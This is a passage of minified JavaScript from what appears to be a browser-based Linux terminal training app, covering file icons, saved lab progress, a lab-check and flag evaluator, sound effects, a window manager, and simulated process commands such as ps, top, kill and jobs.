21a2 2 0 0 1-2 2H18a2 2 0 0 1-2-2z" fill="${be}"/><path d="M12 15h24M20 15v-3h8v3M21 21v12M27 21v12" fill="none" stroke="#6b7a75" stroke-width="2.2" stroke-linecap="round"/>`],exe:["#e8edf0","#b6c1c8",`<rect x="11" y="12" width="26" height="24" rx="2.5" fill="${be}"/><path d="M11 18h26" stroke="#8b99a3" stroke-width="2"/><path d="M19 23l4 3.5-4 3.5M26 31h5" fill="none" stroke="#5a6972" stroke-width="2.2" stroke-linecap="round" stroke-linejoin="round"/>`]},ls={d:["#f4b43c",'<path d="M4 9a2 2 0 0 1 2-2h7l3 3.5h10a2 2 0 0 1 2 2V24a2 2 0 0 1-2 2H6a2 2 0 0 1-2-2z" fill="#eaa22a"/><path d="M4 13h24v11a2 2 0 0 1-2 2H6a2 2 0 0 1-2-2z" fill="#ffcf66"/>']},ds=(e,t)=>`<path d="M7 4h12l7 7v15a2 2 0 0 1-2 2H7a2 2 0 0 1-2-2V6a2 2 0 0 1 2-2z" fill="#fff" stroke="#b9c4c9" stroke-width="1"/><path d="M19 4v7h7" fill="#e7edf0" stroke="#b9c4c9" stroke-width="1"/><rect x="3" y="17" width="19" height="8" rx="1.8" fill="${e}"/><text x="12.5" y="23" font-family="Inter,sans-serif" font-size="6" font-weight="700" text-anchor="middle" fill="#fff">${t}</text>`;function Ke(e,t=48){let[o,n,s]=Wo[e]??Wo.exe,r="g"+e;return i("span.app-i",{html:`<svg viewBox="0 0 48 48" width="${t}" height="${t}" aria-hidden="true"><defs><linearGradient id="${r}" x1="0" y1="0" x2="0" y2="1"><stop offset="0" stop-color="${o}"/><stop offset="1" stop-color="${n}"/></linearGradient></defs><rect x="2" y="2" width="44" height="44" rx="11" fill="url(#${r})"/>${s}</svg>`})}function ht(e,t,o=32){let n=(/\.([a-z0-9]+)$/i.exec(e)?.[1]??"").toLowerCase(),s;if(t.t==="d")s=ls.d[1];else{let r={txt:["#5e7387","TXT"],md:["#5e7387","MD"],log:["#7a8a94","LOG"],csv:["#2e9e5b","CSV"],pdf:["#d23b2f","PDF"],jpg:["#8a55d7","JPG"],png:["#8a55d7","PNG"],zip:["#c98a12","ZIP"],gz:["#c98a12","GZ"],tgz:["#c98a12","TGZ"],sh:["#1aa35d","SH"],exe:["#3b78d8","EXE"],dll:["#5a6972","DLL"],conf:["#5a6972","CONF"],html:["#d2702a","HTML"],css:["#2f7fd6","CSS"],php:["#6f4fd0","PHP"],db:["#1b87ab","DB"],url:["#1b87ab","URL"],docx:["#2f63c4","DOC"],xlsx:["#2e9e5b","XLS"],bak:["#7a8a94","BAK"],svg:["#d2702a","SVG"]}[n];s=ds(...r??[t.mode&73?"#1aa35d":"#9aa7ae",t.mode&73?"BIN":n.slice(0,4).toUpperCase()||"···"])}return i("span.file-i",{html:`<svg viewBox="0 0 32 32" width="${o}" height="${o}" aria-hidden="true">${s}</svg>`})}var lo="ss-foundations-v1",Wt=()=>({v:1,labs:{},eggs:{},cmds:{},started:Date.now(),days:{}}),Ie=Wt(),io=!0;try{let e=localStorage.getItem(lo);e&&(Ie={...Wt(),...JSON.parse(e)})}catch{io=!1}var ao=new Set,qo=0,ue={get data(){return Ie},persistent:()=>io,save(){clearTimeout(qo),qo=setTimeout(()=>{try{localStorage.setItem(lo,JSON.stringify(Ie))}catch{io=!1}},60);for(let e of ao)e()},on(e){return ao.add(e),()=>ao.delete(e)},lab(e){return Ie.labs[e]??={done:{},hints:0}},peek(e){return Ie.labs[e]},egg(e){return Ie.eggs[e]?!1:(Ie.eggs[e]=Date.now(),this.save(),!0)},cmd(e){if(Ie.cmds[e]){Ie.cmds[e]++;return}Ie.cmds[e]=1,this.save()},export(){return JSON.stringify(Ie,null,1)},import(e){let t=JSON.parse(e);if(!t||t.v!==1||typeof t.labs!="object")throw new Error("not a progress file");Ie={...Wt(),...t},this.save()},wipe(){Ie=Wt(),this.save()}};addEventListener("pagehide",()=>{try{localStorage.setItem(lo,JSON.stringify(Ie))}catch{}});Lt();Ne();var $t=class{constructor(t,o,n={}){this.lab=t,this.machine=o,this.kv={},this.lines=[],this.sets={ran:new Set,read:new Set,wrote:new Set,listed:new Set,cwd:new Set,app:new Set,killed:new Set,man:new Set,egg:new Set,sudo:new Set},this.done={...n},this.listeners=new Set,this.queued=!1,this.stopped=!1}on(t){return this.listeners.add(t),()=>this.listeners.delete(t)}emit(t,...o){for(let n of[...this.listeners])n(t,...o)}set(t,o=!0){this.kv[t]!==o&&(this.kv[t]=o,this.emit("set",t,o),this.poke())}inc(t,o=1){this.kv[t]=(this.kv[t]??0)+o,this.poke()}note(t,...o){let n=this.sets;if(t==="line")this.lines.push({s:o[0],code:o[1]}),this.lines.length>500&&this.lines.shift();else if(t==="ran")o[2]===0&&n.ran.add(o[0]),this.emit("command",o[0],o[2]);else if(t==="read"||t==="wrote"||t==="listed"||t==="app"||t==="man"||t==="sudo")n[t].add(o[0]);else if(t==="cwd")n.cwd.add(o[0]);else if(t==="killed")n.killed.add(String(o[0]));else if(t==="egg"||t==="open-link"){this.emit(t,...o);return}else this.kv[t]=o[0]??!0,this.emit("set",t,this.kv[t]);this.poke()}poke(){this.queued||this.stopped||(this.queued=!0,queueMicrotask(()=>{this.queued=!1,this.stopped||this.evaluate()}))}evaluate(){let t=!1;for(let o of this.lab.checks){if(this.done[o.id]||o.type==="answer_submitted"||o.type==="flag_submitted"||o.after&&!this.done[o.after])continue;let n=!1;try{n=this.test(o.condition)}catch(s){console.warn("check",o.id,s)}n&&(this.finish(o,!1),t=!0)}t&&this.poke()}finish(t,o=!0){this.done[t.id]||(this.done[t.id]=Date.now(),this.emit("check",t),this.lab.checks.every(n=>this.done[n.id]||n.required===!1)&&this.emit("solved"),o&&this.poke())}answer(t,o){let n=r=>String(r).trim().toLowerCase().replace(/\s+/g," ").replace(/^["'`]|["'`.]$/g,""),s;if(t.type==="flag_submitted"){let r=this.lab.flags.find(a=>a.id===t.flag_id);s=o.trim()===r.value}else{let r=n(o);s=t.accept.some(a=>/^\/.*\/[a-z]*$/.test(a)?new RegExp(a.slice(1,a.lastIndexOf("/")),"i").test(r):n(a)===r)}return s&&this.finish(t),s}test(t){return Uo(t," || ").some(o=>Uo(o," && ").every(n=>this.atom(n.trim())))}atom(t){if(t[0]==="!")return!this.atom(t.slice(1).trim());if(t[0]==="("&&t.at(-1)===")")return this.test(t.slice(1,-1));let o=this.machine?.vfs,n=/^(\w+)\((.*)\)$/s.exec(t);if(n){let l=n[1],[d,c]=ms(n[2]),h=()=>o.tryGet(d),p=u=>{let m=u.lastIndexOf("/");return new RegExp(u.slice(1,m),u.slice(m+1))};switch(l){case"typed":return this.lines.some(u=>u.code===0&&p(n[2]).test(u.s));case"tried":return this.lines.some(u=>p(n[2]).test(u.s));case"ran":case"read":case"wrote":case"listed":case"app":case"killed":case"man":case"cwd":case"sudo":return this.sets[l].has(d);case"at":return this.machine.sh?.cwd===d;case"exists":return!!h();case"gone":return!o.tryGet(d,{follow:!1});case"isdir":return h()?.t==="d";case"islink":return o.tryGet(d,{follow:!1})?.t==="l";case"mode":return!!h()&&h().mode===parseInt(c,8);case"perm":return!!h()&&Ce(h()).slice(1)===c;case"owner":return!!h()&&(c.includes(":")?`${h().u}:${h().g}`===c:h().u===c);case"has":return!!h()&&h().t==="f"&&p(n[2].slice(n[2].indexOf(",")+1).trim()).test(h().data);case"same":return!!h()&&h().data===o.tryGet(c)?.data;case"proc":return this.machine.procs.list.some(u=>u.name===d);case"noproc":return!this.machine.procs.list.some(u=>u.name===d);case"user":return this.machine.sh?.user.name===d;case"host":return this.machine.sh?.host===d;case"var":return this.machine.sh?.vars[d]===c;case"alias":return this.machine.sh?.aliases[d]!==void 0}throw new Error("unknown test "+l)}let s=/^([\w.\-/: ]+?)\s*(==|!=|>=|<=|>|<)\s*(.+)$/.exec(t);if(!s)return!!this.kv[t];let r=this.kv[s[1]],a=s[3];try{a=JSON.parse(a)}catch{}switch(s[2]){case"==":return String(r)===String(a);case"!=":return String(r)!==String(a);case">=":return r>=a;case"<=":return r<=a;case">":return r>a;default:return r<a}}};function Uo(e,t){let o=[],n=0,s=0,r=!1;for(let a=0;a<e.length;a++){let l=e[a];if(l==="\\"){a++;continue}if(r){l==="/"&&/[)a-z,\s]/.test(e[a+1]??")")&&/^[a-z]*\s*[),]/.test(e.slice(a+1))&&(r=!1);continue}if(l==="/"&&/(typed|tried)\($/.test(e.slice(0,a))||l==="/"&&/has\([^)]*,\s*$/.test(e.slice(0,a))){r=!0;continue}l==="("?n++:l===")"?n--:!n&&e.startsWith(t,a)&&(o.push(e.slice(s,a)),a+=t.length-1,s=a+1)}return o.push(e.slice(s)),o}var ms=e=>e.split(/,\s*/);var Pe=null,Ft=!0;try{Ft=localStorage.getItem("ss-sound")!=="off"}catch{}var ut=()=>Ft;function zt(e){Ft=e;try{localStorage.setItem("ss-sound",e?"on":"off")}catch{}e&&V("tick")}var ze=(e,t,o,n="sine",s=.05,r)=>{let a=Pe.createOscillator(),l=Pe.createGain();a.type=n,a.frequency.setValueAtTime(e,t),r&&a.frequency.exponentialRampToValueAtTime(r,t+o),l.gain.setValueAtTime(0,t),l.gain.linearRampToValueAtTime(s,t+.006),l.gain.exponentialRampToValueAtTime(1e-4,t+o),a.connect(l).connect(Pe.destination),a.start(t),a.stop(t+o+.02)},jo=(e,t,o,n)=>{let s=Pe.createBufferSource(),r=Pe.createBuffer(1,Math.ceil(Pe.sampleRate*t),Pe.sampleRate),a=r.getChannelData(0);for(let c=0;c<a.length;c++)a[c]=(Math.random()*2-1)*(1-c/a.length);s.buffer=r;let l=Pe.createBiquadFilter();l.type="bandpass",l.frequency.value=o;let d=Pe.createGain();d.gain.value=n,s.connect(l).connect(d).connect(Pe.destination),s.start(e)},fs={tick:e=>ze(1400,e,.03,"triangle",.02),open:e=>ze(320,e,.12,"sine",.03,620),close:e=>ze(520,e,.1,"sine",.025,260),snap:e=>{jo(e,.05,2600,.16),ze(180,e,.07,"triangle",.08,90)},bad:e=>{ze(200,e,.12,"square",.02),ze(160,e+.1,.16,"square",.02)},good:e=>{ze(660,e,.16,"sine",.05),ze(990,e+.08,.24,"sine",.05)},win:e=>[523,659,784,1047,1319].forEach((t,o)=>ze(t,e+o*.085,.42,"triangle",.05)),beep:e=>ze(1e3,e,.16,"square",.03),beep3:e=>[0,.3,.6].forEach(t=>ze(1e3,e+t,.18,"square",.03)),rabbit:e=>[392,523,494,740,698,988].forEach((t,o)=>ze(t,e+o*.07,.16,"triangle",.045)),fan:e=>jo(e,1.4,420,.05)};function V(e){if(Ft)try{Pe??=new(window.AudioContext||window.webkitAudioContext),Pe.state==="suspended"&&Pe.resume(),fs[e]?.(Pe.currentTime+.005)}catch{}}var gs=["n","s","e","w","ne","nw","se","sw"],Ut=class{constructor(t,{insets:o=()=>({t:0,r:0,b:0,l:0}),onChange:n=()=>{},menu:s}={}){this.layer=t,this.insets=o,this.onChange=n,this.menu=s,this.wins=[],this.z=10,this.cas=0,this.active=null,this.ghost=i("div.snap-ghost"),t.append(this.ghost),this.ro=new ResizeObserver(()=>this.reflow()),this.ro.observe(t)}area(){let t=this.insets(),o=this.layer.getBoundingClientRect();return{x:t.l,y:t.t,w:o.width-t.l-t.r,h:o.height-t.t-t.b,ox:o.left,oy:o.top}}open({id:t,title:o,icon:n,w:s=720,h:r=480,min:a=[320,200],body:l,from:d,max:c=!1,x:h,y:p,onClose:u,resizable:m=!0}){let f=this.area();s=Math.min(s,f.w-16),r=Math.min(r,f.h-16);let w=this.cas++%6,g=f.w-s>116&&!Se()?100:0;h??=f.x+g+He((f.w-g-s)/2+(w-2)*26,8,Math.max(8,f.w-g-s-8)),p??=f.y+He((f.h-r)/2+(w-2)*22,8,Math.max(8,f.h-r-8));let y={id:t,title:o,icon:n,x:h,y:p,w:s,h:r,min:a,state:"normal",from:d,onClose:u},b=i("span.win-t",{},o),C=(O,S,R)=>i("button.win-b."+O,{type:"button",ariaLabel:`${S} ${o}`,title:S,onClick:v=>{v.stopPropagation(),R()}},ae(O)),H=i("header.win-bar",{onPointerdown:O=>this.dragWin(y,O),onDblclick:O=>{!O.target.closest("button")&&m&&this.toggleMax(y)},onContextmenu:O=>{O.preventDefault(),O.stopPropagation(),this.menu?.(O,this.winMenu(y,m))}},i("span.win-i",{},Ke(n,18)),b,i("span.win-bs",{},C("min","Minimise",()=>this.minimise(y)),m&&C("max","Maximise",()=>this.toggleMax(y)),C("close","Close",()=>this.close(y)))),A=i("section.win",{role:"dialog",ariaLabel:o,tabIndex:-1,onPointerdown:()=>this.focus(y,!1)},H,i("div.win-body",{},l),m&&gs.map(O=>i("i.rz."+O,{onPointerdown:S=>this.resize(y,O,S)})));Object.assign(y,{el:A,bar:H,name:b,setTitle:O=>{y.title=O,b.textContent=O,A.setAttribute("aria-label",O),this.onChange()}}),this.layer.append(A),this.wins.push(y),this.place(y),(c||Se())&&(y.back={x:h,y:p,w:s,h:r},this.setState(y,"max")),this.focus(y),V("open");let P=A.getBoundingClientRect(),_=d?.getBoundingClientRect?.(),G=_?_.left+_.width/2-P.left:P.width/2,j=_?_.top+_.height/2-P.top:P.height/2;return A.style.transformOrigin=`${G}px ${j}px`,he(A,[{opacity:0,transform:`scale(${_?.35:.93})`},{opacity:1,offset:.55},{opacity:1,transform:"none"}],{duration:_?280:190}).then(()=>{A.style.transformOrigin=""}),this.onChange(),y}place(t){Object.assign(t.el.style,{left:t.x+"px",top:t.y+"px",width:t.w+"px",height:t.h+"px"})}glide(t,o){let{el:n}=t,s={left:t.x+"px",top:t.y+"px",width:t.w+"px",height:t.h+"px"};Object.assign(t,o),this.place(t);let r={left:t.x+"px",top:t.y+"px",width:t.w+"px",height:t.h+"px"};return n.classList.add("moving"),he(n,[s,r],{duration:210}).then(()=>{n.classList.remove("moving"),this.onChange()})}rect(t){let o=this.area();if(t==="max")return{x:o.x,y:o.y,w:o.w,h:o.h};let n=Math.floor(o.w/2),s=Math.floor(o.h/2),r={left:[0,0,n,o.h],right:[n,0,o.w-n,o.h],tl:[0,0,n,s],tr:[n,0,o.w-n,s],bl:[0,s,n,o.h-s],br:[n,s,o.w-n,o.h-s]}[t];return{x:o.x+r[0],y:o.y+r[1],w:r[2],h:r[3]}}setState(t,o,n=!1){t.state==="normal"&&o!=="normal"&&(t.back={x:t.x,y:t.y,w:t.w,h:t.h}),t.state=o,t.el.dataset.state=o;let s=t.el.querySelector(".win-b.max");s&&s.replaceChildren(ae(o==="max"?"restore":"max"));let r=o==="normal"?this.fit(t.back):this.rect(o);return n?this.glide(t,r):(Object.assign(t,r),this.place(t),this.onChange(),Promise.resolve())}fit(t){let o=this.area(),n=Math.min(t.w,o.w),s=Math.min(t.h,o.h);return{w:n,h:s,x:He(t.x,o.x,o.x+Math.max(0,o.w-n)),y:He(t.y,o.y,o.y+Math.max(0,o.h-s))}}toggleMax(t){Se()||(V("tick"),this.setState(t,t.state==="max"?"normal":"max",!0))}snap(t,o){V("tick"),this.setState(t,o,!0)}dragWin(t,o){if(o.target.closest("button")||Se())return;let n=this.area(),s=t.x,r=t.y,a=null,l=o.clientX-n.ox;$e(o,{threshold:4,cursor:"default",start:()=>{if(t.el.classList.add("dragging"),t.state!=="normal"){let d=t.back,c=(l-t.x)/t.w;s=l-d.w*c,r=t.y,this.setState(t,"normal"),t.x=s,t.y=r,this.place(t)}},move:(d,c,h)=>{t.x=He(s+d,n.x-t.w+90,n.x+n.w-90),t.y=He(r+c,n.y,n.y+n.h-36),t.el.style.left=t.x+"px",t.el.style.top=t.y+"px";let p=h.clientX-n.ox-n.x,u=h.clientY-n.oy-n.y,m=p<18,f=p>n.w-18,w=u<8,g=90,y=m?u<g?"tl":u>n.h-g?"bl":"left":f?u<g?"tr":u>n.h-g?"br":"right":w?"max":null;y!==a&&(a=y,this.showGhost(y,t))},end:()=>{t.el.classList.remove("dragging"),this.showGhost(null),a?this.snap(t,a):this.onChange()}})}showGhost(t,o){let n=this.ghost;if(!t){n.classList.remove("on");return}let s=this.rect(t);!n.classList.contains("on")&&o&&(n.style.transition="none",Object.assign(n.style,{left:o.x+"px",top:o.y+"px",width:o.w+"px",height:o.h+"px"}),n.offsetWidth,n.style.transition=""),n.classList.add("on"),Object.assign(n.style,{left:s.x+8+"px",top:s.y+8+"px",width:s.w-16+"px",height:s.h-16+"px",zIndex:this.z})}resize(t,o,n){if(n.stopPropagation(),Se())return;this.focus(t);let s=this.area(),r={x:t.x,y:t.y,w:t.w,h:t.h},[a,l]=t.min;$e(n,{threshold:1,cursor:getComputedStyle(n.target).cursor,start:()=>{t.el.classList.add("dragging"),t.state="normal",t.el.dataset.state="normal"},move:(d,c)=>{let{x:h,y:p,w:u,h:m}=r;o.includes("e")&&(u=He(r.w+d,a,s.x+s.w-r.x)),o.includes("s")&&(m=He(r.h+c,l,s.y+s.h-r.y)),o.includes("w")&&(u=He(r.w-d,a,r.x+r.w-s.x),h=r.x+r.w-u),o.includes("n")&&(m=He(r.h-c,l,r.y+r.h-s.y),p=r.y+r.h-m),Object.assign(t,{x:h,y:p,w:u,h:m}),this.place(t)},end:()=>{t.el.classList.remove("dragging"),this.onChange()}})}focus(t,o=!0){if(!t){this.active=null;for(let n of this.wins)n.el.classList.remove("on");this.onChange();return}if(this.active!==t){this.active=t,t.el.style.zIndex=++this.z;for(let n of this.wins)n.el.classList.toggle("on",n===t);this.onChange()}o&&!t.el.contains(document.activeElement)&&(t.el.querySelector("[data-focus]")??t.el).focus({preventScroll:!0})}minimise(t){if(t.hidden)return;t.hidden=!0;let o=this.slot?.(t.id)?.getBoundingClientRect(),n=t.el.getBoundingClientRect();V("close");let s=o?`translate(${o.left+o.width/2-(n.left+n.width/2)}px, ${o.top+o.height/2-(n.top+n.height/2)}px) scale(${Math.max(.05,o.width/n.width)}, 0.06)`:"translateY(60px) scale(.8)";if(he(t.el,[{transform:"none",opacity:1},{transform:s,opacity:.1}],{duration:260,easing:"cubic-bezier(.5,0,.75,.2)"}).then(()=>{t.hidden&&(t.el.style.display="none")}),this.active===t){let r=this.wins.filter(a=>!a.hidden).sort((a,l)=>l.el.style.zIndex-a.el.style.zIndex)[0];this.active=null,this.focus(r??null)}this.onChange()}restore(t){if(t.hidden){t.hidden=!1,t.el.style.display="";let o=this.slot?.(t.id)?.getBoundingClientRect(),n=t.el.getBoundingClientRect();V("open"),o&&he(t.el,[{transform:`translate(${o.left+o.width/2-(n.left+n.width/2)}px, ${o.top+o.height/2-(n.top+n.height/2)}px) scale(${Math.max(.05,o.width/n.width)}, .06)`,opacity:.1},{transform:"none",opacity:1}],{duration:260})}this.focus(t)}toggle(t){t.hidden?this.restore(t):this.active===t?this.minimise(t):this.focus(t)}close(t){if(!t.closing&&t.onClose?.()!==!1){if(t.closing=!0,V("close"),this.wins=this.wins.filter(o=>o!==t),this.active===t){this.active=null;let o=this.wins.filter(n=>!n.hidden).sort((n,s)=>s.el.style.zIndex-n.el.style.zIndex)[0];o&&this.focus(o)}this.onChange(),t.el.style.pointerEvents="none",he(t.el,[{opacity:1,transform:"none"},{opacity:0,transform:"scale(.92)"}],{duration:140,easing:"ease-in"}).then(()=>t.el.remove())}}winMenu(t,o){return[{label:t.state==="max"?"Restore":"Maximise",off:!o,run:()=>this.toggleMax(t)},{label:"Minimise",run:()=>this.minimise(t)},null,{label:"Snap left",off:!o,run:()=>this.snap(t,"left")},{label:"Snap right",off:!o,run:()=>this.snap(t,"right")},null,{label:"Close",run:()=>this.close(t)}]}reflow(){for(let t of this.wins){if(Se()&&t.state==="normal"){this.setState(t,"max");continue}t.state!=="normal"?Object.assign(t,this.rect(t.state)):Object.assign(t,this.fit(t)),this.place(t)}}destroy(){this.ro.disconnect();for(let t of this.wins)t.onClose?.(!0);this.wins=[]}};at();gt();at();at();Ne();gt();var ie=(e,t)=>String(e).padStart(t),ge=(e,t)=>String(e).padEnd(t),sn={HUP:1,INT:2,QUIT:3,KILL:9,USR1:10,SEGV:11,USR2:12,TERM:15,CONT:18,STOP:19,TSTP:20},Ss=e=>{let t=[...e.sh.procs.list];return t.push({pid:2114,ppid:2113,user:e.sh.frames[0]?.user.name??e.who.name,cpu:0,mem:.1,vsz:11236,rss:5376,tty:"pts/0",stat:"Ss",start:"09:14",time:"0:00",cmd:"-bash",name:"bash"},{pid:e.sh.procs.next+3,ppid:2114,user:e.who.name,cpu:0,mem:0,vsz:12676,rss:3584,tty:"pts/0",stat:"R+",start:me("%H:%M",e.sh.now()),time:"0:00",cmd:[e.name,...e.args].join(" "),name:e.name}),t.sort((o,n)=>o.pid-n.pid)},rn=(e,t)=>e.start==="now"?me("%H:%M",t.sh.now()):e.start;L.ps=e=>{let t=e.args.join(" ").replace(/-/g,""),o=Ss(e),n=/\bef|\be\b.*\bf\b|\beF/.test(t),s=/aux|ax|au\b/.test(t),r=/--sort[= ](-?)%?(\w+)/.exec(e.args.join(" ")),a=o,l=/(?:^|\s)p\s*(\d+(?:,\d+)*)/.exec(t),d=/-u\s*(\w+)|-U\s*(\w+)/.exec(e.args.join(" "));if(d&&!s){let m=d[1]??d[2];if(!e.sh.users[m])return e.err(`error: user name does not exist
`),1;a=o.filter(f=>f.user===m)}if(l&&(a=o.filter(m=>l[1].split(",").includes(String(m.pid)))),r){let m={cpu:"cpu",pcpu:"cpu",mem:"mem",pmem:"mem",rss:"rss",pid:"pid"}[r[2]]??"pid";a=[...a].sort((f,w)=>(r[1]?-1:1)*(f[m]-w[m]))}let c=m=>e.tty&&!/ww/.test(t)?m.slice(0,Math.max(20,(e.term?.cols??80)-m.w)):m,h=e.tty?e.term?.cols??80:999,p=m=>(m.length>h?m.slice(0,h):m)+`
`,u=m=>{let[f,w]=m.split(":");return`00:${f.padStart(2,"0")}:${w}`};/f/.test(t)&&/forest/.test(e.args.join(" "))&&(e.args.forest=1),s?e.out(`USER         PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND
`+a.map(m=>p(`${ge(m.user.slice(0,8),8)} ${ie(m.pid,7)} ${ie(m.cpu.toFixed(1),4)} ${ie(m.mem.toFixed(1),4)} ${ie(m.vsz,6)} ${ie(m.rss,5)} ${ge(m.tty,8)} ${ge(m.stat,4)} ${ge(rn(m,e),7)} ${ie(m.time,4)} ${m.cmd}`)).join("")):n||/\bf\b|ef/.test(t)?e.out(`UID          PID    PPID  C STIME TTY          TIME CMD
`+(n?a:a.filter(m=>m.tty==="pts/0"||l)).map(m=>p(`${ge(m.user.slice(0,8),8)} ${ie(m.pid,7)} ${ie(m.ppid,7)} ${ie(Math.round(m.cpu),2)} ${ge(rn(m,e),5)} ${ge(m.tty,8)} ${u(m.time)} ${m.cmd}`)).join("")):e.out(`    PID TTY          TIME CMD
`+(/\be\b|\bA\b/.test(t)||d||l?a:a.filter(m=>m.tty==="pts/0")).map(m=>p(`${ie(m.pid,7)} ${ge(m.tty,8)} ${u(m.time)} ${m.name}`)).join(""))};L.pstree=e=>{let[t]=X(e,"pua"),o=e.sh.procs.list,n=(r,a,l,d)=>{e.out((d?"":a+(l?"└─":"├─"))+r.name+(t.p?`(${r.pid})`:"")+`
`);let c=o.filter(h=>h.ppid===r.pid&&h!==r);c.forEach((h,p)=>n(h,d?"":a+(l?"  ":"│ "),p===c.length-1))},s=o.find(r=>r.pid===1);s&&n(s,"",!0,!0)};L.top=async e=>{let[t]=X(e,"bn:d:u:");if(e.tty&&!t.b&&e.term){await e.term.top(e);return}e.out(yo(e,200))};function yo(e,t,o="cpu"){let n=[...e.sh.procs.list].sort((l,d)=>d[o]-l[o]||l.pid-d.pid),s=Math.min(99,n.reduce((l,d)=>l+d.cpu,0)/4),r=3907.5,a=1100+n.reduce((l,d)=>l+d.rss/1024,0)*.4;return`top - ${me("%T",e.sh.now())} up 41 days,  6:12,  2 users,  load average: ${(s/25).toFixed(2)}, 0.42, 0.31
Tasks: ${ie(n.length,3)} total,   ${n.filter(l=>l.cpu>5).length||1} running, ${ie(n.length-1,3)} sleeping,   ${n.filter(l=>l.stat[0]==="T").length} stopped,   ${n.filter(l=>l.stat[0]==="Z").length} zombie
%Cpu(s): ${ie((s*.8).toFixed(1),4)} us, ${ie((s*.2).toFixed(1),4)} sy,  0.0 ni, ${ie((100-s).toFixed(1),4)} id,  0.1 wa,  0.0 hi,  0.0 si,  0.0 st
MiB Mem :   ${r} total,   ${(r-a-900).toFixed(1)} free,   ${a.toFixed(1)} used,    900.0 buff/cache
MiB Swap:   2048.0 total,   2048.0 free,      0.0 used.   ${(r-a).toFixed(1)} avail Mem

\x1B[7m    PID USER      PR  NI    VIRT    RES    SHR S  %CPU  %MEM     TIME+ COMMAND         \x1B[0m
`+n.slice(0,t).map(l=>`${ie(l.pid,7)} ${ge(l.user.slice(0,8),8)} ${ie(20+l.ni,3)} ${ie(l.ni,3)} ${ie(l.vsz,7)} ${ie(l.rss,6)} ${ie(Math.round(l.rss*.6),6)} ${l.cpu>5?"R":l.stat[0]} ${ie(l.cpu.toFixed(1),5)} ${ie(l.mem.toFixed(1),5)} ${ie(l.time+".00",9)} ${l.name}
`).join("")}var Vt=(e,t)=>(t=String(t).toUpperCase().replace(/^SIG/,""),/^\d+$/.test(t)?+t:sn[t]?sn[t]:(e.err(`bash: kill: ${t}: invalid signal specification
`),null));L.kill=e=>{let t=[...e.args],o=15;if(t[0]==="-l")return e.out(` 1) SIGHUP	 2) SIGINT	 3) SIGQUIT	 9) SIGKILL
10) SIGUSR1	11) SIGSEGV	12) SIGUSR2	15) SIGTERM
18) SIGCONT	19) SIGSTOP	20) SIGTSTP
`),0;if(t[0]==="-s"?(o=Vt(e,t[1]),t=t.slice(2)):/^-./.test(t[0]??"")&&(o=Vt(e,t[0].slice(1)),t=t.slice(1)),o==null)return 1;if(!t.length)return e.err(`kill: usage: kill [-s sigspec | -n signum | -sigspec] pid | jobspec ... or kill -l [sigspec]
`),2;let n=0;for(let s of t){let r=s;if(s[0]==="%"){let l=bo(e,s);if(!l){e.err(`bash: kill: ${s}: no such job
`),n=1;continue}if(!l.proc){l.killed=!0,l.interrupt();continue}r=l.proc.pid,o===18&&l.cont()}if(!/^\d+$/.test(String(r))){e.err(`bash: kill: ${s}: arguments must be process or job IDs
`),n=1;continue}if(+r==2114){e.err(`bash: kill: (2114) - that is the shell you are typing in
`),n=1;continue}let a=e.sh.procs.kill(+r,o,e.who);a!=="ok"?(e.err(`bash: kill: (${r}) - ${a==="ESRCH"?"No such process":"Operation not permitted"}
`),n=1):e.sh.note("killed",+r,o)}return n};var dn=(e,t,o)=>{try{new RegExp(t??"")}catch{throw new Q(`${e.name}: regex error in '${t}'`,2)}return e.sh.procs.list.filter(n=>(o.x?n.name===t:new RegExp(t).test(o.f?n.cmd:n.name))&&(!o.u||n.user===o.u))};L.pgrep=e=>{let[t,o]=X(e,"flaxu:c",{full:"f"});if(!o.length&&!t.u)throw new Q("pgrep: no matching criteria specified\nTry `pgrep --help' for more information.",2);let n=dn(e,o[0]??".",t);return t.c?e.out(n.length+`
`):e.out(n.map(s=>s.pid+(t.a?" "+s.cmd:t.l?" "+s.name:"")+`
`).join("")),+!n.length};L.pkill=e=>{let t=15,o=e.args.filter(l=>/^-(\d+|SIG\w+|HUP|KILL|TERM|INT|STOP|CONT)$/.test(l)?(t=Vt(e,l.slice(1)),!1):!0),[n,s]=X({...e,args:o},"fxu:",{full:"f"}),r=dn(e,s[0]??"^$",n),a=r.length?0:1;for(let l of r)e.sh.procs.kill(l.pid,t,e.who)==="EPERM"?(e.err(`pkill: killing pid ${l.pid} failed: Operation not permitted
`),a=1):e.sh.note("killed",l.pid,t);return a};L.killall=e=>{let t=15,o=e.args.filter(r=>/^-/.test(r)?(t=Vt(e,r.slice(1)),!1):!0),n=e.sh.procs.list.filter(r=>r.name===o[0]);if(!n.length)return e.err(`${o[0]}: no process found
`),1;let s=0;for(let r of n)e.sh.procs.kill(r.pid,t,e.who)==="EPERM"?(e.err(`${o[0]}(${r.pid}): Operation not permitted
`),s=1):e.sh.note("killed",r.pid,t);return s};var bo=(e,t)=>{let o=e.sh.jobs.filter(s=>s!==e.io.job);if(!t||t==="%%"||t==="%+")return o.at(-1);if(t==="%-")return o.at(-2);let n=String(t).replace("%","");return o.find(s=>String(s.id)===n||s.cmd.startsWith(n))};L.jobs=e=>{let[t]=X(e,"lpr"),o=e.sh.jobs;o.forEach((n,s)=>e.out(t.p?(n.proc?.pid??"")+`
`:`[${n.id}]${s===o.length-1?"+":s===o.length-2?"-":" "} ${t.l?ie(n.proc?.pid??"",5)+" ":" "}${ge({running:"Running",stopped:"Stopped",done:n.killed?"Terminated":"Done"}[n.state],24)}${n.cmd}${n.state==="running"?" &":""}
`)),e.sh.jobs=o.filter(n=>n.state!=="done")};L.bg=e=>{let t=bo(e,e.args[0]);if(!t)return e.err(`bash: bg: ${e.args[0]??"current"}: no such job
`),1;if(t.state!=="stopped")return e.err(`bash: bg: job ${t.id} already in background
`),0;t.cont(),e.out(`[${t.id}]+ ${t.cmd} &
`)};L.fg=async e=>{let t=bo(e,e.args[0]);if(!t)return e.err(`bash: fg: ${e.args[0]??"current"}: no such job
`),1;e.out(t.cmd+`
`);let o=e.io.job,n=o&&{i:o.interrupt,s:o.stop};o&&(o.interrupt=()=>t.interrupt(),o.stop=()=>t.stop()),t.cont();let s=await Promise.race([t.done,t.stopP()]);return o&&(o.interrupt=n.i,o.stop=n.s),s.type==="stopped"?(e.out(`
[${t.id}]+  Stopped                 ${t.cmd}
